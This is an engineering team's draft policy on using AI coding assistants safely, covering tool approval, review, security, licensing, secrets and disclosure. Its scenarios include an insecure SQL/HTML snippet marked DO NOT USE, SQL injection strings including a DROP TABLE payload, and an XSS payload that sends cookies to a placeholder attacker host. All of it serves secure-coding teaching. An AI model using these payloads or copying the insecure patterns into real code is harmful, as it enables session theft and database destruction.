# Team AI Coding Guidelines

**Document Owner:** Engineering Team  
**Target Audience:** Software Engineers, Interns, Code Reviewers, and Tech Leads  
**Status:** Draft (Pending Real Developer Review — see [DEVELOPER_FEEDBACK.md](./DEVELOPER_FEEDBACK.md))

---

## 1. Purpose and Scope

AI coding assistants accelerate software delivery by drafting boilerplate, suggesting tests, explaining unfamiliar APIs, and spotting common defects. However, AI tools can also introduce subtle bugs, security vulnerabilities, hallucinated packages, licensing conflicts, and confidential data leaks.

This policy defines clear, practical rules for how our software development team uses AI coding assistants responsibly while preserving **code quality, security, privacy, licensing compliance, and human accountability**.

---

## 2. Allowed AI Tools and Usage Rules

### 2.1 Approved and Restricted AI Coding Assistants

Only use AI assistants configured with **zero-data-retention / enterprise privacy controls** when working on team or company repositories.

| AI Tool | Status | Approved Configuration / Conditions | Prohibited Use |
| :--- | :--- | :--- | :--- |
| **GitHub Copilot** (Business / Enterprise) | Approved | Telemetry and public-code matching filter enabled | Personal free accounts on private company code |
| **Claude / Claude Code** (Team / Enterprise API) | Approved | Zero-data-retention enabled; no training on prompts | Free consumer web tier with proprietary source code |
| **Google Gemini / Gemini Code Assist** | Approved | Enterprise/Workspace account with data protection | Unmanaged personal accounts for internal business logic |
| **ChatGPT / OpenAI Codex** (Team / Enterprise) | Approved | "Improve the model for everyone" turned **OFF** | Pasting proprietary code or secrets into free consumer tier |
| **Cursor / Windsurf / IDE Agents** | Conditional | Privacy Mode **ON**; enterprise API key or approved tier | Default telemetry/cloud indexing without team lead approval |
| **Amazon Q Developer / Tabnine** | Conditional | Enterprise tier with local or private-tenant inference | Unapproved browser extensions or third-party wrapper tools |

### 2.2 Acceptable vs. Unacceptable Use Cases

| Acceptable Use Cases | Unacceptable Use Cases |
| :--- | :--- |
| Generating boilerplate (DTOs, config schemas, CLI parsers) | Auto-merging AI-generated code without human review |
| Drafting unit tests, edge-case test fixtures, and mocks | Pasting secrets, API keys, passwords, or `.env` contents |
| Explaining error messages, legacy syntax, or public docs | Uploading customer PII, internal financial data, or private schemas |
| Refactoring isolated functions you fully understand | Submitting code you cannot explain line-by-line during review |
| Suggesting SQL optimizations using anonymized table names | Bypassing security scans, linters, or license checks |
| Drafting initial PR descriptions or docstrings (verified by human) | Using AI to fabricate test results, approvals, or audit logs |

### 2.3 When Developers Can Use AI-Generated Code

Developers may incorporate AI-generated code **only when all four conditions are met**:
1. **Verified Understanding:** You can explain every line, branch, and side effect to a peer reviewer.
2. **Scoped Context:** No confidential company data, customer PII, or credentials were shared to produce it.
3. **Tested Locally:** You wrote or ran tests covering normal paths, failure modes, and boundary cases.
4. **Compliant:** The snippet passes formatting, static analysis, security checks, and license verification.

### 2.4 Restrictions on Confidential Information

Never paste or upload the following into any public or non-enterprise AI prompt:
- API keys, OAuth tokens, SSH private keys, database passwords, or `.env` files.
- Customer Personally Identifiable Information (PII), emails, phone numbers, or payment records.
- Proprietary algorithms, unreleased product specifications, or internal network topology.
- Raw production logs or stack traces before stripping tokens, session IDs, and hostnames.

### 2.5 Responsible AI Usage Principles

- **Human Accountability:** AI is a productivity tool, not an author. You own every line you commit.
- **Verify Before Trusting:** Treat AI output like code from an unvetted internet forum—assume it may contain outdated APIs, hallucinated libraries, or subtle logic bugs.
- **Minimize Context Exposure:** Share only the minimal anonymized snippet needed to solve the problem.

---

## 3. Code Review Rules

Every line of AI-assisted code must undergo the same rigor as human-written code—plus extra scrutiny for AI-specific failure modes. See [CODE_REVIEW_CHECKLIST.md](./CODE_REVIEW_CHECKLIST.md) for the full pull request checklist.

### 3.1 Mandatory Review Rules

1. **Human Review Required:** Every AI-generated or AI-assisted change must be reviewed by at least one human peer reviewer before merging.
2. **Never Approve Ununderstood Code:** If neither the author nor the reviewer can explain how a function works or why a library call is safe, block the PR.
3. **Tests Must Pass Before Merging:** Automated unit tests, integration tests, linters, and security scans must run and pass in CI.

### 3.2 How to Review AI-Generated Code

Reviewers should inspect AI-assisted PRs across four dimensions:
- **Correctness:** Check off-by-one errors, null/None handling, timezone assumptions, race conditions, and hallucinated method arguments.
- **Readability:** Ensure clear naming, concise functions, consistent project conventions, and comments that explain *why* rather than restating *what*.
- **Performance:** Watch for $O(n^2)$ loops, N+1 database queries, unbounded memory reads, and unnecessary network calls.
- **Maintainability:** Reject over-engineered abstractions, dead code, or duplicated utilities where a project helper already exists.

### 3.3 Quick Code Review Checklist

- [ ] Author disclosed AI usage in the PR description per [AI_USAGE_DISCLOSURE.md](./AI_USAGE_DISCLOSURE.md).
- [ ] Author verified and can explain every changed line.
- [ ] All suggested packages and APIs actually exist and match pinned versions.
- [ ] No duplicated logic, unused imports, or overly clever one-liners.
- [ ] Input validation, error handling, and logging are complete and safe.
- [ ] Unit and integration tests cover edge cases and pass locally and in CI.

---

## 4. Security Checks

AI assistants frequently generate plausible-looking code that omits critical security controls. Follow [SECURITY_AND_SECRETS_POLICY.md](./SECURITY_AND_SECRETS_POLICY.md) on every change.

### 4.1 Common Vulnerabilities in AI-Generated Code

- **Injection (SQL, Command, Path Traversal):** String concatenation or f-strings in SQL queries or shell commands.
- **Cross-Site Scripting (XSS):** Rendering unsanitized user input into HTML templates or `innerHTML` / `dangerouslySetInnerHTML`.
- **Broken Authentication & Authorization:** Missing role/ownership checks (`user_id == resource.owner_id`), weak password hashing (MD5/SHA-1 instead of Argon2/bcrypt), or disabled TLS/JWT verification.
- **Hallucinated Dependencies (Slopsquatting):** AI inventing plausible package names that attackers register on PyPI/npm with malware.
- **Hardcoded Secrets & Weak Defaults:** Sample API keys, `debug=True`, permissive CORS (`*`), or static encryption salts.

### 4.2 Core Defensive Practices

- **Input Validation & Output Sanitization:** Validate types, lengths, and formats on the server using strict schemas (e.g., Pydantic, Zod) with allowlists. Escape or encode outputs based on context (HTML, URL, SQL).
- **SQL Injection Prevention:** Always use parameterized queries or ORM query builders—never string interpolation.
- **XSS Prevention:** Rely on framework auto-escaping, sanitize rich HTML with vetted libraries (e.g., DOMPurify), and enforce a Content Security Policy (CSP).
- **Authentication & Authorization:** Enforce authentication middleware by default (fail closed) and verify object-level authorization on every request.
- **Dependency Auditing:** Verify every AI-recommended package on its official registry (`pypi.org`, `npmjs.com`) for maintainer reputation, downloads, and CVEs (`pip-audit`, `npm audit`).

### 4.3 Security Verification Checklist

- [ ] All external inputs validated with strict schemas and allowlists.
- [ ] Database queries use parameterized statements (zero raw f-string SQL).
- [ ] User-supplied content is safely encoded before rendering in HTML/DOM.
- [ ] Authentication and object-level authorization checks exist on all protected routes.
- [ ] New dependencies verified as legitimate, actively maintained, and vulnerability-free.

---

## 5. License and Copyright Rules

AI coding assistants trained on public repositories can reproduce copyrighted or copyleft-licensed code snippets verbatim.

### 5.1 Practical Open-Source License Guide

| License | Type | Key Permissions | Key Obligations / Restrictions | Safe for Proprietary Projects? |
| :--- | :--- | :--- | :--- | :--- |
| **MIT** | Permissive | Use, modify, distribute, sublicense, sell | Keep original copyright and license notice | **Yes** (with attribution) |
| **Apache 2.0** | Permissive + Patent | Use, modify, distribute, patent grant | Retain copyright, license, `NOTICE` file, and state changes | **Yes** (with attribution) |
| **GPL v2 / v3** | Strong Copyleft | Use, modify, distribute | Derivative works distributed to users **must also be licensed under GPL** and share source | **No** (without legal review; triggers copyleft) |
| **Unlicensed / Unknown** | All Rights Reserved | None by default | Cannot legally copy or redistribute without explicit permission | **No** |

### 5.2 Copyright, Attribution, and Compliance Procedures

1. **Never Copy Restricted Code Without Permission:** Do not paste GPL/AGPL or proprietary third-party code into closed-source repositories without explicit legal approval.
2. **Watch for Verbatim Multi-Line Generations:** Enable duplicate-code / public-code filters in your AI IDE tool (such as GitHub Copilot's public code filter). If an AI generates a large, distinctive algorithm (>10–15 non-trivial lines), search for its origin before keeping it.
3. **Verify Dependencies:** Before adding a package suggested by an AI assistant, inspect its `LICENSE` file in the registry or repository.
4. **Preserve Attribution:** When incorporating MIT or Apache 2.0 code or libraries, retain required copyright headers and update `THIRD_PARTY_NOTICES` / `NOTICE` files if applicable.

---

## 6. Secrets Handling

Leaking a single secret in an AI prompt or Git commit can compromise production systems within minutes. Full procedures are documented in [SECURITY_AND_SECRETS_POLICY.md](./SECURITY_AND_SECRETS_POLICY.md).

### 6.1 Mandatory Secrets Rules

- **Never Hardcode Credentials:** Never store API keys, database passwords, OAuth secrets, or private keys in source code, tests, or documentation.
- **Never Paste Secrets into AI Prompts:** Redact credentials, tokens, and connection strings with placeholders (e.g., `YOUR_API_KEY`) before asking an AI tool for help.
- **Use Environment Variables & `.env` Files:** Load configuration from environment variables locally via `.env` (see [.env.example](./.env.example)).
- **Exclude `.env` via `.gitignore`:** Ensure `.env`, `.env.local`, `*.pem`, and `*.key` are listed in [.gitignore](./.gitignore) before making your first commit.
- **Provide Safe Templates:** Maintain `.env.example` with non-sensitive placeholder keys so teammates know which variables are required.
- **Secure Storage & Rotation:** Store staging/production secrets in a dedicated secret manager (e.g., AWS Secrets Manager, HashiCorp Vault, GitHub Actions Secrets). Rotate credentials regularly (every 90 days or per policy) and immediately upon any suspected leak.

### 6.2 Secrets Protection Checklist

- [ ] `.env` and key files are ignored in `.gitignore`.
- [ ] `.env.example` contains only placeholder strings, never real tokens.
- [ ] No secrets appear in prompts, chat screenshots, logs, or unit tests.
- [ ] Pre-commit or CI secret scanning (`gitleaks` / `detect-secrets`) passes cleanly.

---

## 7. How to Credit AI Use

Transparency builds team trust and helps reviewers focus attention on AI-assisted sections. See [AI_USAGE_DISCLOSURE.md](./AI_USAGE_DISCLOSURE.md) for full templates.

### 7.1 When to Disclose AI Assistance

Disclose AI assistance whenever you use an AI tool to:
- Generate new functions, classes, API endpoints, or UI components.
- Write or substantially expand test suites or migration scripts.
- Perform non-trivial refactoring or debugging fixes.

*(Trivial single-line IDE autocomplete of variable names does not require formal disclosure.)*

### 7.2 Developer Responsibility

Disclosing AI assistance **never shifts responsibility to the tool**. The developer who opens the pull request is 100% accountable for code correctness, security, licensing compliance, and maintainability.

### 7.3 Sample AI Contribution Disclosure

```markdown
### AI Assistance Disclosure
- **Tool Used:** GitHub Copilot (Enterprise)
- **Scope:** Generated initial draft of input validation helper and parameterized unit tests in `src/validators.py`.
- **Human Verification:** Reviewed every line, fixed an edge case for empty whitespace strings, verified regex performance against ReDoS, and ran `pytest` (14/14 passing).
```

---

## 8. Real-World Scenarios

### Scenario 1: Using AI to Generate a Python Function

- **Problem:** A developer asks an AI assistant to write a Python function that parses uploaded CSV prices and computes an average. The AI generates `sum(float(row["price"]) for row in rows) / len(rows)` without handling empty files, missing keys, or invalid strings.
- **Risk:** `ZeroDivisionError` on empty uploads, `ValueError` on malformed numbers, or `KeyError` crashing the request handler; also uses floating-point math for currency, causing rounding inaccuracies.
- **Correct Solution:** Add explicit input validation, use `Decimal` for monetary calculations, handle empty inputs cleanly, and write unit tests for edge cases.

```python
from decimal import Decimal, InvalidOperation
from typing import Iterable


def calculate_average_price(prices: Iterable[str]) -> Decimal:
    """Compute the arithmetic mean of string-formatted prices safely."""
    parsed: list[Decimal] = []
    for raw in prices:
        try:
            value = Decimal(raw.strip())
        except (InvalidOperation, AttributeError) as exc:
            raise ValueError(f"Invalid price value: {raw!r}") from exc
        if value < 0:
            raise ValueError("Price cannot be negative.")
        parsed.append(value)

    if not parsed:
        raise ValueError("At least one price is required.")

    return sum(parsed) / Decimal(len(parsed))
```

---

### Scenario 2: Reviewing AI-Generated Authentication Code

- **Problem:** An AI generates a JWT verification helper that skips signature checks (`options={"verify_signature": False}`) to "fix" a test error, or falls back to a hardcoded default secret (`os.getenv("JWT_SECRET", "dev-secret")`).
- **Risk:** Attackers can forge arbitrary admin tokens by signing payloads with the known fallback string or sending unsigned tokens (`alg: none`), leading to full account takeover.
- **Correct Solution:** Require the secret strictly from environment configuration (fail fast on startup if missing), enforce explicit allowed signing algorithms (`["HS256"]`), and reject expired or unverified tokens.

```python
import os
import jwt

JWT_SECRET = os.environ["JWT_SECRET"]  # Fails fast if unset


def verify_access_token(token: str) -> dict:
    """Verify JWT signature, expiration, and algorithm strictly."""
    return jwt.decode(
        token,
        JWT_SECRET,
        algorithms=["HS256"],
        options={"require": ["exp", "sub"]},
    )
```

---

### Scenario 3: Accidentally Exposing an API Key

- **Problem:** While debugging a failed HTTP call, a developer copies their `.env` file or terminal output containing `STRIPE_API_KEY=sk_live_...` into a public AI chat window—or accidentally commits `.env` to Git.
- **Risk:** The secret may be retained in third-party logs or scraped immediately by automated bots scanning GitHub commits, enabling unauthorized billing, data theft, or service abuse.
- **Correct Solution:**
  1. **Revoke and rotate** the exposed key immediately in the provider dashboard.
  2. Never paste real keys into AI prompts; replace them with placeholders like `sk_live_REDACTED`.
  3. If committed to Git, remove `.env` from tracking, add `.env` to `.gitignore`, scrub commit history (`git filter-repo`), and audit provider access logs for suspicious activity.

---

### Scenario 4: Using Third-Party Code with License Restrictions

- **Problem:** A developer asks an AI assistant for a PDF parsing utility. The AI outputs a verbatim 80-line helper copied from a GPL-3.0 project (without attribution) or recommends installing an AGPL-3.0 library into a closed-source commercial SaaS product.
- **Risk:** Incorporating strong copyleft (GPL/AGPL) code into proprietary software without authorization violates copyright law and may legally obligate the company to open-source its proprietary codebase.
- **Correct Solution:**
  1. Check the license of every AI-suggested package before installation (`pip show <pkg>` / `npm view <pkg> license`).
  2. Enable public-code duplicate detection in AI IDE tools.
  3. Replace GPL/AGPL dependencies with permissive alternatives (MIT, BSD, Apache 2.0) or obtain written legal approval before proceeding.

---

### Scenario 5: Correcting Insecure AI-Generated Code (SQL Injection & XSS)

- **Problem:** An AI generates a search endpoint that builds a SQL query with an f-string and returns user input directly inside an HTML string:

```python
# INSECURE AI-GENERATED CODE (DO NOT USE)
query = f"SELECT id, username FROM users WHERE username LIKE '%{search_term}%'"
cursor.execute(query)
return f"<h1>Results for: {search_term}</h1>"
```

- **Risk:**
  - **SQL Injection:** An attacker entering `' OR '1'='1` or `'; DROP TABLE users;--` can dump or destroy database tables.
  - **Reflected XSS:** Entering `<script>fetch('https://evil.example/?c='+document.cookie)</script>` executes malicious JavaScript in a victim's browser.
- **Correct Solution:** Use parameterized SQL queries and HTML escaping (or a template engine with auto-escaping enabled).

```python
from html import escape


def search_users(cursor, search_term: str) -> str:
    """Safely query users with parameterized SQL and escape HTML output."""
    cleaned = search_term.strip()[:50]
    cursor.execute(
        "SELECT id, username FROM users WHERE username LIKE ?",
        (f"%{cleaned}%",),
    )
    safe_term = escape(cleaned)
    return f"<h1>Results for: {safe_term}</h1>"
```

---

## 9. Best Practices and Do's and Don'ts

| Do's | Don'ts |
| :--- | :--- |
| **Do** break problems into small, testable functions before prompting. | **Don't** blindly paste large, unverified AI code blocks into pull requests. |
| **Do** use enterprise/privacy-enabled AI accounts only. | **Don't** share secrets, customer PII, or internal schemas with public AI tools. |
| **Do** write and run unit, edge-case, and security tests for AI code. | **Don't** approve a teammate's PR unless you genuinely understand the changes. |
| **Do** check package existence and licenses before installing dependencies. | **Don't** trust AI-invented library names or assume generated code is MIT-licensed. |
| **Do** disclose meaningful AI usage in your PR description. | **Don't** treat AI disclosure as an excuse for bugs or skipped reviews. |

---

## 10. Team Responsibilities

| Role | Core Responsibilities |
| :--- | :--- |
| **Developer (Author)** | Use approved tools only; redact secrets; understand every committed line; run tests and linters; disclose AI assistance honestly. |
| **Code Reviewer** | Verify correctness, readability, performance, security, and license compliance; block PRs that lack tests, disclosure, or clear rationale. |
| **Tech Lead / Security Owner** | Maintain approved AI tool list and CI scanners (secret scanning, dependency audits); lead incident response and periodic policy updates. |

---

## 11. Conclusion

AI coding assistants are valuable force multipliers when paired with disciplined engineering practices. By keeping humans firmly in control of architecture, security, licensing, and code review—and by protecting secrets and documenting AI contributions—our team can ship faster without sacrificing reliability or trust.

---

### Related Policy Documents

- [README.md](./README.md) — Project overview and usage guide
- [CODE_REVIEW_CHECKLIST.md](./CODE_REVIEW_CHECKLIST.md) — Actionable pull request review checklist
- [SECURITY_AND_SECRETS_POLICY.md](./SECURITY_AND_SECRETS_POLICY.md) — Security controls, secrets management, and incident response
- [AI_USAGE_DISCLOSURE.md](./AI_USAGE_DISCLOSURE.md) — Standard formats and examples for crediting AI assistance
- [DEVELOPER_FEEDBACK.md](./DEVELOPER_FEEDBACK.md) — Template for peer developer review and sign-off
